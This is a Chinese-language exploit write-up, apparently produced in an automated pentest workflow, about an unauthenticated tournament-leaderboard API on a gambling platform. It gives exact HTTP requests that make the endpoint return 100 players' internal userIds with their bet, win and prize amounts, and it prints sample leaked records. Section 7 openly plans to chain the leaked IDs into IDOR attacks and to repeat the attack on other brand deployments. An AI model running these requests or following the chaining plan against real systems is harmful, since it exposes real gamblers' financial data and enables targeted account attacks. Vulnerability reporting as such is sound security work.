# platform 系博彩平台 赛事排行榜零凭据批量泄露玩家 userId 与资金流水

## 一、结论（一句话）
`GET /api/v2/bonuses/tournaments/last-multiple` 在**完全无 Authorization/Cookie**的情况下，
仅凭客户端可控 query 参数 `getTop=1&maxTopPlayers=100` 即返回 200 / 39599B，
泄露赛事在赛前 100 名的**内部 userId** 与 **bet（投注额）/ win（赢取额）/ points / 奖品金额**。
两次独立采样 md5 逐字节一致（6fa8f1292ba7b3a9c09341f282d1b944），可匿名批量拉取玩家身份与资金流水。

定级 medium：不触达余额、不改资金、不构成资金下发通道；但为 IDOR / 社工 / 定向枚举提供精确的目标账号清单与资金画像。

## 二、前置条件
- 零凭据：不需要任何账号、Cookie 或 `Authorization` 头（实测 `sent_Authorization=False`）。
- 直连目标：`requests(trust_env=False)` 或 `curl --noproxy '*'`，带普通浏览器 UA 与 `Accept: application/json`。
- 串行、请求间隔 ≥1.5s（避免被边缘层限速影响采样一致性）。
- 目标为 platform 后端域（本环境 `https://platform.safecasino.com`），不是主站前端域。

## 三、复现步骤（原样可执行）

### Step 0 未路由基线对照（必做，排除 66B 兜底被误判）
```http
GET /api/v1/artexzzq_nonexistent_46526 HTTP/1.1
Host: platform.<brand>.com
User-Agent: <UA>
```
期望：`HTTP 200, 66B, md5=3741d4e9e775f0abd40baa87c1aa8443`
```json
{"status":"error","data":{"messages":[]},"messages":[],"code":404}
```
→ 记住这个 66B 信封：**之后任何 200 都不等于命中，必须看 body 结构与字节数**。

### Step 1 端点存活 + 参数判型（不带放大参数）
```http
GET /api/v2/bonuses/tournaments/last-multiple?frontendIdentifiers[]=spin_masters HTTP/1.1
Host: platform.<brand>.com
User-Agent: <UA>
Accept: application/json
```
实测：`HTTP 200, 2339B`，`data.spin_masters` 只含 `prizes` 奖品表，**无 topPlayers 数据**。
→ 证明：路由真实存在（非 66B 兜底）、`frontendIdentifiers[]` 是有效参数、默认不返回玩家数据。

### Step 2 主验证：参数放大，匿名拖 100 条
```http
GET /api/v2/bonuses/tournaments/last-multiple?frontendIdentifiers[]=spin_masters&getPrevious=1&maxDepth=1&maxTopPlayers=100&getTop=1&lang=en HTTP/1.1
Host: platform.<brand>.com
User-Agent: <UA>
Accept: application/json
```
实测：`HTTP 200, 39599B, md5=6fa8f1292ba7b3a9c09341f282d1b944`，请求头中无 Authorization。

响应结构：
```json
data.spin_masters = {
  "id": 142,
  "title": "Spin Masters",
  "startsAt": "2026-11-07 17:00:00",
  "endsAt": "2026-11-10 17:00:00",
  "totalMoneyPrize": 500,
  "totalPrizePlaces": 0,
  "topPlayers": [ /* 100 条 */ ]
}
```
`topPlayers` 每条字段：`['place','userId','username','nickname','points','bet','win','rate','prizes']`

样本前 5 条（username 为平台自身脱敏形式，userId 为明文）：
```json
{"place":1,"userId":240354,"username":"vhpp**","points":693.0,"win":133885.0,"bet":125907.0,"prizes":{"moneyAmount":{"amount":100.0,"currencyCode":"EUR"}},"rate":1.06}
{"place":2,"userId":209984,"username":"ales**","points":601.0,"win":44817.0,"bet":46065.0,"prizes":{"moneyAmount":{"amount":90.0,"currencyCode":"EUR"}},"rate":0.97}
{"place":3,"userId":178650,"username":"cozm**","points":1697.0,"win":32373.0,"bet":38271.0,"prizes":{"moneyAmount":{"amount":75.0,"currencyCode":"EUR"}},"rate":0.85}
{"place":4,"userId":265008,"username":"gurr**","points":2094.0,"win":25762.0,"bet":27362.0,"prizes":{"moneyAmount":{"amount":70.0,"currencyCode":"EUR"}},"rate":0.94}
{"place":5,"userId":269472,"username":"mpri**","points":1918.0,"win":26082.0,"bet":26593.0,"prizes":{"moneyAmount":{"amount":60.0,"currencyCode":"EUR"}},"rate":0.98}
```
统计：100 条 userId 去重后仍 100 个（min 3670 / max 324536），`bet` 合计 690144.0，`win` 合计 671065.0。

### Step 3 稳定性：两次独立采样
同一请求间隔 1.5s 再发一次：
```
Shot1: 200 / 39599B / md5=6fa8f1292ba7b3a9c09341f282d1b944
Shot2: 200 / 39599B / md5=6fa8f1292ba7b3a9c09341f282d1b944
byte_identical_across_shots = True
```
→ 排除随机、缓存、伪造响应，确认是稳定可复现的数据泄露。

### Step 4 参数可控性对照（证明是客户端可放大的读面，不是恒公开字段）
| 请求 | 结果 |
|---|---|
| 仅 `?frontendIdentifiers[]=<brand>` | 200 / **2339B**，只含 prizes 奖品表 |
| `+&getPrevious=1&maxDepth=1&maxTopPlayers=100&getTop=1&lang=en` | 200 / **39599B**，吐出 100 条玩家资金记录 |
| 完全不带 `frontendIdentifiers[]` | 400 / 205B `{"frontendIdentifiers":"This value should not be blank."}`（真实 handler 字段校验） |
| 未路由基线 `/api/v1/artexzzq_nonexistent_46526` | 200 / 66B `{code:404}` 兜底信封，与 39599B 明确不同 |

同一 URL 匿名与带已登录会话响应能力面相同（匿名已可读全量，无需任何身份）。

## 四、判据（四条全中才成立）
1. Step1 = 200 且 `data.<brand>.prizes` 有数据、`topPlayers` 为空 → 路由真实、参数有效。
2. Step2 = 200 且 `topPlayers` 条数 == `maxTopPlayers`，每条含明文 `userId` 与非零 `bet`/`win`。
3. Step2 请求头 `Authorization` 不存在（匿名）；Step3 两次 md5 完全一致。
4. Step4 = 400 `"This value should not be blank."`，且与 66B 未路由兜底不同。

## 五、失败时的常见原因
- **401/403 或 `apiErrorCode:32`** → 该部署这条路由挂了鉴权（本环境不是），换端点或先拿会话。
- **topPlayers 为空 / 无 userId / bet·win 归零** → 已脱敏或参数名改版，别当漏洞。
- **带与不带 `getTop` 响应逐字节相同（都 2339B）** → 参数未生效，多半 `frontendIdentifiers[]` 写错，或该赛事无在赛玩家。
- **只有 66B `{code:404}`** → 打到未路由兜底，检查路径与 Host（要 platform 后端域，不是主站前端域）。
- **换品牌标识取不到数据** → `frontendIdentifiers[]` 取自前端 JS 里调该接口的入参（非凭据），先从前端 bundle 里抓再试。

## 六、证伪条件
若以下任一成立，本结论不成立：
- 去掉 Authorization 后返回 401/403 / 274B `apiErrorCode:32`；
- `topPlayers` 为空或被脱敏（无 userId，或 bet/win 归零）；
- `getTop=1&maxTopPlayers=100` 与不带参响应逐字节相同（说明不是参数放大）。
四条均被上述实测直接否定。

## 七、影响边界与后续复用价值
- 泄露内容：平台内部 `userId`（线性可枚举）+ 在赛玩家的投注额/赢取额/积分/奖品金额。
- 与同族 IDOR 面关系：与 `/api/v2/user/statistics/{userId}` 等按 userId 取数的 IDOR 面**同一套 userId 空间**，可直接把本接口当「目标账号清单生成器」——先匿名拉 100 个高流水 userId，再逐一对 IDOR 面取值/试越权。
- 不含：余额读写、资金下发、提现能力。故定 medium，不得当作资金链路打通的证据。
- 同平台其他品牌部署（如 platform.<other-brand>.com）大概率同源，换 `frontendIdentifiers[]` 即可试；但**本环境仅在 platform.safecasino.com 实测过**，换站需重新跑 Step0–Step4 全套判据。

## 八、证据落盘（本环境）
- 脚本：`/root/artex/data/tasks/164/i46526/w6_expose_proof.py`
- 原始响应：`expose_shot1.bin`、`expose_shot2.bin`
- 汇总：`expose_proof.json`
- 本批请求由本机 python3 requests 直连（trust_env=False，不走平台采集代理），故无 traffic_refs 可绑，证据以上述落盘文件与命令输出为准。